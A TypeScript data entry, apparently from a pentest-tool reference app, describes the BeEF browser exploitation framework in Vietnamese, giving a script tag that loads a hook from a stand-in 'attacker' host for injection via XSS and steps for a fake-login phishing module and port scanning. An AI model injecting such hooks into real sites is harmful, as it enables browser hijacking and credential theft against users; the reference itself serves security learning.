import type { KaliTool } from "../vulnerabilities";

export const beEFTool: KaliTool = {
  name: "BeEF",
  category: "Exploitation",
  description:
    "Browser Exploitation Framework - Tập trung vào khai thác lỗ hổng web browser. Rất hữu ích khi kết hợp với XSS.",
  usage: "beef-xss",
  flags: [
    { flag: "Hook URL", desc: "http://attacker:3000/hook.js" },
    { flag: "Panel", desc: "http://attacker:3000/ui/panel" },
    { flag: "Commands", desc: "Browser commands & modules" },
  ],
  example: `# Khởi động BeEF
beef-xss

# Hook script để inject vào XSS
<script src="http://attacker:3000/hook.js"></script>

# Sau khi hook được browser:
1. Mở panel: http://127.0.0.1:3000/ui/panel
2. Chọn hooked browser
3. Commands → Social Engineering → Fake Login
4. Commands → Network → Port Scanner`,
};
